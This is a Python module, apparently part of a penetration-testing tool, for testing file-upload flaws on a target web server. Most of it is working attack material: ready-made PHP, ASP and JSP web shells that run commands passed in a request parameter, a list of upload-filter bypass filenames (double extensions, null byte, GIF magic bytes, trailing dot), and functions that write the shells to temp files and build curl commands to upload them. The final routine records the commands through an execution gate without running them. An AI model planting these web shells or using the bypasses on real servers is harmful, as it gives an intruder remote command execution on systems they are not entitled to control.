import json
import shlex
import logging
from typing import Optional

_logger = logging.getLogger(__name__)

WEB_SHELLS = {
    "php_simple": '<?php system($_GET["cmd"]); ?>',
    "php_verbose": '<?php if(isset($_REQUEST["cmd"])){echo "<pre>";$cmd = ($_REQUEST["cmd"]);system($cmd);echo "</pre>";die;}?>',
    "asp_simple": '<% Response.Write(CreateObject("WScript.Shell").Exec(Request.QueryString("cmd")).StdOut.ReadAll()) %>',
    "jsp_simple": '<%@page import="java.io.*"%><% String cmd = request.getParameter("cmd"); Process p = Runtime.getRuntime().exec(cmd); BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream())); String line; while ((line = br.readLine()) != null) { out.println(line); } %>',
    "php_short": '<?=`$_GET[0]`?>',
}

BYPASS_TECHNIQUES = [
    {"name": "extension_whitelist", "payload": "shell.php.jpg", "description": "Double extension bypass"},
    {"name": "null_byte", "payload": "shell.php%00.jpg", "description": "Null byte truncation"},
    {"name": "content_type", "payload": "image/jpeg", "description": "MIME type spoofing"},
    {"name": "magic_bytes", "payload": "GIF89a;shell.php", "description": "GIF magic bytes + PHP code"},
    {"name": "case_insensitive", "payload": "shell.PhP", "description": "Case variation bypass"},
    {"name": "dot_ending", "payload": "shell.php.", "description": "Trailing dot bypass (Windows)"},
    {"name": "unicode", "payload": "shell.php%81", "description": "Unicode character bypass"},
    {"name": "nested_ext", "payload": "shell.php.txt", "description": "Nested extension confusion"},
]


class FileUploadTester:
    def __init__(self, target_url: str, field_name: str = "file"):
        self.target = target_url.rstrip("/")
        self.field = field_name

    def generate_shell_payload(self, shell_type: str = "php_simple") -> str:
        return WEB_SHELLS.get(shell_type, WEB_SHELLS["php_simple"])

    def generate_curl_upload(self, payload_content: str, filename: str, content_type: str = "application/octet-stream") -> str:
        import tempfile
        tmp = tempfile.mktemp(suffix=".txt")
        with open(tmp, "w") as f:
            f.write(payload_content)
        return f"curl -s -F {shlex.quote(self.field)}=@{shlex.quote(tmp)};filename={shlex.quote(filename)} -F 'Content-Type={content_type}' {shlex.quote(self.target)}"

    def generate_bypass_commands(self) -> list[dict]:
        commands = []
        for technique in BYPASS_TECHNIQUES:
            name = technique["name"]
            payload = technique["payload"]
            if name == "content_type":
                cmd = f"curl -s -F {shlex.quote(self.field)}=@{shlex.quote('/tmp/upload_test.txt')};type={shlex.quote('image/jpeg')} {shlex.quote(self.target)}"
            elif name == "magic_bytes":
                cmd = f"curl -s -F {shlex.quote(self.field)}=@{shlex.quote('/tmp/upload_test_gif.txt')} {shlex.quote(self.target)}"
            else:
                cmd = f"curl -s -F {shlex.quote(self.field)}=@{shlex.quote('/tmp/upload_test.txt')};filename={shlex.quote(payload)} {shlex.quote(self.target)}"
            commands.append({"technique": name, "description": technique["description"], "command": cmd})
        return commands


async def prepare_upload_test_files() -> str:
    import tempfile
    files_created = []
    # Standard PHP shell
    tmp1 = tempfile.mktemp(suffix=".txt")
    with open(tmp1, "w") as f:
        f.write(WEB_SHELLS["php_simple"])
    files_created.append(tmp1)
    # PHP with GIF header
    tmp2 = tempfile.mktemp(suffix=".txt")
    with open(tmp2, "w") as f:
        f.write("GIF89a\n" + WEB_SHELLS["php_simple"])
    files_created.append(tmp2)
    return json.dumps({"files": files_created, "note": "Upload test files created in temp directory"}, indent=2)


async def run_file_upload_test(target_url: str, field_name: str = "file") -> str:
    from app.services.gated_exec import deprecated_action
    from app.core.url_policy import validate_url, SSRFError
    import tempfile

    try:
        validate_url(target_url)  # SSRF policy enforcement (P1-C)
    except SSRFError as e:
        return json.dumps({"target": target_url, "error": f"SSRF policy: {e}"}, indent=2)

    tester = FileUploadTester(target_url, field_name)
    results = {"target": target_url, "field": field_name, "tests": []}

    tmp_php = tempfile.mktemp(suffix=".php")
    with open(tmp_php, "w") as f:
        f.write(WEB_SHELLS["php_simple"])

    tmp_gif = tempfile.mktemp(suffix=".gif")
    with open(tmp_gif, "w") as f:
        f.write("GIF89a\n" + WEB_SHELLS["php_simple"])

    test_cases = [
        ("php_shell", tmp_php, "shell.php", "application/x-php"),
        ("gif_header", tmp_gif, "shell.php.gif", "image/gif"),
        ("double_ext", tmp_php, "shell.php.jpg", "application/octet-stream"),
    ]

    for name, filepath, filename, ctype in test_cases:
        cmd = f"curl -s -F {shlex.quote(field_name)}=@{filepath};filename={shlex.quote(filename)} -F 'Content-Type={ctype}' {shlex.quote(target_url)}"
        dep = deprecated_action("curl file upload (multipart -F) is not expressible as typed argv through the gate")
        results["tests"].append({
            "name": name,
            "command": cmd,
            "response": dep.stderr[:500],
            "code": dep.return_code,
            "status": "deprecated",
        })
    return json.dumps(results, indent=2)
